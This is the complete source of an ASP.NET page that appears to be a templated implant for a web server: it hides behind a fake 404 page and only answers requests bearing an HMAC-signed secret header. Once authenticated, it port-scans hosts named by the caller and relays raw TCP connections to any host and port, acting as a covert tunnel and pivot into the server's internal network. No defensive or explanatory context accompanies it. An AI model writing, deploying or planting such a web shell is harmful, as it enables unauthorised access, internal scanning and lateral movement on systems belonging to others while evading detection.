<%@ Page Language="C#" %>
<%@ Import Namespace="System" %>
<%@ Import Namespace="System.IO" %>
<%@ Import Namespace="System.Net" %>
<%@ Import Namespace="System.Net.Sockets" %>
<%@ Import Namespace="System.Security.Cryptography" %>
<%@ Import Namespace="System.Text" %>
<%@ Import Namespace="System.Threading" %>
<script runat="server">
    const string Token = "__BRIDGE_TOKEN__";
    const string HeaderName = "__BRIDGE_HEADER__";
    const long Expiry = __BRIDGE_EXPIRY__;

    static void NotFound(HttpResponse response)
    {
        response.StatusCode = 404;
        response.ContentType = "text/html";
        response.Write("<!DOCTYPE html><html><head><title>404 Not Found</title></head><body><h1>Not Found</h1></body></html>");
    }

    static string Hmac(string message)
    {
        using (var mac = new HMACSHA256(Encoding.UTF8.GetBytes(Token)))
        {
            byte[] digest = mac.ComputeHash(Encoding.UTF8.GetBytes(message));
            var builder = new StringBuilder();
            foreach (byte b in digest)
            {
                builder.Append(b.ToString("x2"));
            }
            return builder.ToString();
        }
    }

    static string Base64UrlDecode(string value)
    {
        string normalized = value.Replace('-', '+').Replace('_', '/');
        while (normalized.Length % 4 != 0)
        {
            normalized += "=";
        }
        return Encoding.UTF8.GetString(Convert.FromBase64String(normalized));
    }

    static void Relay(TcpClient upstream, Stream input, HttpResponse response)
    {
        var socketStream = upstream.GetStream();
        var output = response.OutputStream;
        var reader = new Thread(delegate()
        {
            byte[] buffer = new byte[8192];
            try
            {
                int n;
                while ((n = socketStream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    output.Write(buffer, 0, n);
                    output.Flush();
                }
            }
            catch (Exception) { }
        });
        reader.IsBackground = true;
        reader.Start();
        try
        {
            byte[] buffer = new byte[8192];
            int n;
            while ((n = input.Read(buffer, 0, buffer.Length)) > 0)
            {
                socketStream.Write(buffer, 0, n);
                socketStream.Flush();
            }
            upstream.Client.Shutdown(SocketShutdown.Send);
        }
        catch (Exception) { }
        reader.Join(300000);
    }
</script>
<%
    string value = Request.Headers[HeaderName];
    long now = DateTimeOffset.UtcNow.ToUnixTimeSeconds();
    if (string.IsNullOrEmpty(value) || now > Expiry)
    {
        NotFound(Response);
        Response.End();
        return;
    }
    string[] parts = value.Split('.');
    if (parts.Length != 4)
    {
        NotFound(Response);
        Response.End();
        return;
    }
    long exp;
    if (!long.TryParse(parts[0], out exp) || exp > Expiry || exp < now)
    {
        NotFound(Response);
        Response.End();
        return;
    }
    string message = parts[0] + "." + parts[1] + "." + parts[2];
    if (Hmac(message) != parts[3])
    {
        NotFound(Response);
        Response.End();
        return;
    }
    string action = parts[1];
    string target = Base64UrlDecode(parts[2]);
    if (action == "ping")
    {
        Response.ContentType = "text/plain";
        Response.Write("ok");
        return;
    }
    if (action == "probe")
    {
        var open = new StringBuilder("[");
        string body;
        using (var reader = new StreamReader(Request.InputStream))
        {
            body = reader.ReadToEnd();
        }
        int checkedPorts = 0;
        foreach (string portText in body.Split(','))
        {
            int port;
            if (checkedPorts >= 32 || !int.TryParse(portText.Trim(), out port) || port <= 0 || port > 65535)
            {
                continue;
            }
            checkedPorts++;
            try
            {
                using (var probe = new TcpClient())
                {
                    var task = probe.ConnectAsync(target, port);
                    if (task.Wait(1500))
                    {
                        if (open.Length > 1) { open.Append(','); }
                        open.Append(port);
                    }
                }
            }
            catch (Exception) { }
        }
        open.Append(']');
        Response.ContentType = "application/json";
        Response.Write(open.ToString());
        return;
    }
    if (action != "connect" || target.Length == 0)
    {
        NotFound(Response);
        Response.End();
        return;
    }
    int split = target.LastIndexOf(':');
    if (split <= 0)
    {
        NotFound(Response);
        Response.End();
        return;
    }
    string host = target.Substring(0, split);
    int remotePort = int.Parse(target.Substring(split + 1));
    try
    {
        var upstream = new TcpClient();
        upstream.Connect(host, remotePort);
        Response.StatusCode = 200;
        Response.ContentType = "application/octet-stream";
        Response.Headers["Cache-Control"] = "no-store";
        Relay(upstream, Request.InputStream, Response);
        upstream.Close();
    }
    catch (Exception)
    {
        if (!Response.IsClientConnected)
        {
            Response.End();
        }
        Response.StatusCode = 502;
    }
%>
